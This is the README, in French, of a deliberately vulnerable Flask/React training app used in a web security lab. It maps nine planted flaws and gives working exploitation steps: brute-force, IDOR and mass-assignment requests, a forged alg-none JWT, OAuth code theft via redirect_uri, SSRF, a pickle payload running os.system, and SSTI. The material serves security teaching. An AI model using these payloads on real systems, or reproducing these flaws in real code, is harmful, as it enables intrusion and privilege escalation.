# campusconnect (version vulnerable) -- TP2

API Flask + frontend React (CDN, aucun `npm install` requis) utilisee dans le
TP2 (Blocs A a I, hors Bloc G demontre uniquement sur crAPI). Neuf failles
volontaires couvrant authentification, IDOR, JWT, OAuth, securite API, SSRF,
deserialisation et SSTI. **Usage pedagogique uniquement, en environnement
isole.**

## Installation

```bash
cd campusconnect
python -m venv venv
venv\Scripts\activate          # Linux/Mac : source venv/bin/activate
pip install -r requirements.txt
python init_db.py
flask --app app run --port 5002
```

Ouvrir `http://127.0.0.1:5002` (interface React complete : connexion,
inscription, profil, evenements, inscriptions, admin).

**Comptes locaux :**

| Identifiant | Mot de passe | Role |
|---|---|---|
| admin | Admin#2024 | admin |
| alice | alice123 | user (id 2) |
| bob | bob123 | user (id 3) |

**Comptes CampusID** (mock du fournisseur d'identite tiers, pas de mot de
passe -- choisis dans une liste) : `alice.campusid`, `bob.campusid`,
`victime.campusid`.

## Carte des vulnerabilites (reservee a l'enseignant)

| # | Bloc | Fichier | Faille |
|---|---|---|---|
| A | Auth | `app.py`, route `/api/auth/login` | Brute force : aucune limite de tentatives |
| B | IDOR | `app.py`, routes `/api/profile/<id>` et `/api/registrations/<id>` | Aucune verification que l'ID demande appartient a l'utilisateur authentifie |
| C | JWT | `auth.py`, `decode_token()` | Secret faible (`campus2024`) + confiance aveugle dans l'`alg` annonce par le token (accepte `alg: none`) |
| D | OAuth | `app.py`, routes `/campusid/authorize` et `/api/oauth/callback` | `redirect_uri` jamais verifie contre une liste blanche ; `state` jamais verifie cote callback |
| E | API | `app.py`, `update_profile()` et `register_event()` | Mass assignment (`role`, `paid`) ; `get_profile()` renvoie `password_hash` (exposition excessive) |
| F | SSRF | `app.py`, route `/api/profile/<id>/avatar-from-url` | L'URL fournie par le client est recuperee par le serveur sans aucune validation d'hote/IP |
| H | Deserialisation | `app.py`, route `/api/profile/import` | `pickle.loads()` applique directement a une entree non fiable (RCE possible) |
| I | SSTI / logique metier | `app.py`, route `/api/events/<id>/preview` | `render_template_string()` applique au gabarit fourni par le client (pas seulement a des variables) ; aucune verification que l'appelant est l'organisateur |

## Exploitation pas a pas

### A. Brute force

```bash
python -c "
import requests
for pwd in ['123456','password','bob123']:
    r = requests.post('http://127.0.0.1:5002/api/auth/login', json={'username':'bob','password':pwd})
    print(pwd, '->', r.status_code)
"
```
Aucun code 429, aucun verrou : `bob123` finit par reussir sans aucune limite.

### B. IDOR + E. Exposition excessive

```bash
TOKEN=$(curl -s -X POST http://127.0.0.1:5002/api/auth/login \
  -H "Content-Type: application/json" -d '{"username":"alice","password":"alice123"}' \
  | python3 -c "import json,sys;print(json.load(sys.stdin)['token'])")

curl -s http://127.0.0.1:5002/api/profile/1 -H "Authorization: Bearer $TOKEN"
```
Alice (id 2) lit le profil de l'admin (id 1), **hash de mot de passe inclus**.

### E. Mass assignment (elevation de privileges)

```bash
curl -s -X PUT http://127.0.0.1:5002/api/profile/2 \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"role":"admin"}'
```
Alice devient admin en ajoutant simplement `"role":"admin"` au corps de sa
propre mise a jour de profil -- reconnectez-vous pour obtenir un nouveau
token reflettant ce role, puis testez `/api/admin/users`.

### C. JWT `alg: none`

```python
import base64, json
def b64url(data): return base64.urlsafe_b64encode(data).rstrip(b"=")
header  = {"alg": "none", "typ": "JWT"}
payload = {"sub": 1, "username": "admin", "role": "admin", "exp": 9999999999}
token = (b64url(json.dumps(header).encode()) + b"." +
         b64url(json.dumps(payload).encode()) + b".").decode()
print(token)
```
Utilisez ce token (sans aucune signature) directement dans
`Authorization: Bearer <token>` sur `/api/admin/users` : acces admin complet,
sans jamais vous etre connecte.

### D. OAuth -- vol du code d'autorisation via `redirect_uri`

1. Demarrez un serveur attaquant : `python -m http.server 9003`
2. Forgez un lien CampusID avec `redirect_uri` pointant vers ce serveur :
   ```
   http://127.0.0.1:5002/campusid/authorize?client_id=campusconnect&redirect_uri=http://127.0.0.1:9003/steal&state=xyz
   ```
3. Une victime qui clique ce lien et autorise envoie son code d'autorisation
   **a l'attaquant**, pas a campusconnect.
4. L'attaquant echange ce code lui-meme :
   `GET http://127.0.0.1:5002/api/oauth/callback?code=<code_vole>`
   -> redirection avec un token valide pour le compte de la victime.

### F. SSRF (Server-Side Request Forgery)

```bash
curl -s -X POST http://127.0.0.1:5002/api/profile/2/avatar-from-url \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"url":"http://127.0.0.1:5002/api/admin/users"}'
```
Le serveur effectue lui-meme la requete vers l'URL fournie et renvoie un
extrait de la reponse (`source_preview`). En ciblant une adresse interne
(un autre conteneur, un port de service, voire campusconnect lui-meme sur
une route que le navigateur de la victime n'atteindrait pas), un attaquant
contourne les restrictions reseau normalement imposees cote client.

### H. Deserialisation non securisee (pickle)

```bash
# 1. Recuperer un format de sauvegarde "legitime"
curl -s http://127.0.0.1:5002/api/profile/2/export -H "Authorization: Bearer $TOKEN"

# 2. Forger un objet pickle malveillant (demo locale, sans danger) :
python3 -c "
import pickle, base64, os
class Payload:
    def __reduce__(self):
        return (os.system, ('touch /tmp/pwned_via_pickle',))
print(base64.b64encode(pickle.dumps(Payload())).decode())
"

# 3. Envoyer ce payload a l'import
curl -s -X POST http://127.0.0.1:5002/api/profile/import \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"backup":"<base64_genere_a_l_etape_2>"}'
```
`pickle.loads()` execute le code porte par l'objet des la deserialisation,
avant meme que la donnee restauree ne soit utilisee -- la commande
`os.system(...)` s'execute cote serveur sans qu'aucun mot de passe ni
jeton d'administration n'ait ete necessaire.

### I. Server-Side Template Injection (SSTI)

```bash
# Preuve de concept (calcul execute cote serveur) :
curl -s -X POST http://127.0.0.1:5002/api/events/1/preview \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"template":"Bonjour {{7*7}}"}'
# {"rendered":"Bonjour 49"}

# Exploitation plus poussee (acces a la configuration Flask) :
curl -s -X POST http://127.0.0.1:5002/api/events/1/preview \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"template":"{{ config }}"}'
```
`49` prouve que `{{7*7}}` a ete **evalue** par le moteur Jinja2 cote
serveur et non simplement affiche : le champ destine a de simples
variables ("Bonjour {{ name }}") est en realite traite comme un gabarit
executable, ouvrant la voie a une lecture de configuration sensible puis,
par des gadgets Jinja2 connus, a une execution de code arbitraire.

## Reinitialiser la base

```bash
rm -f campusconnect.db
python init_db.py
```
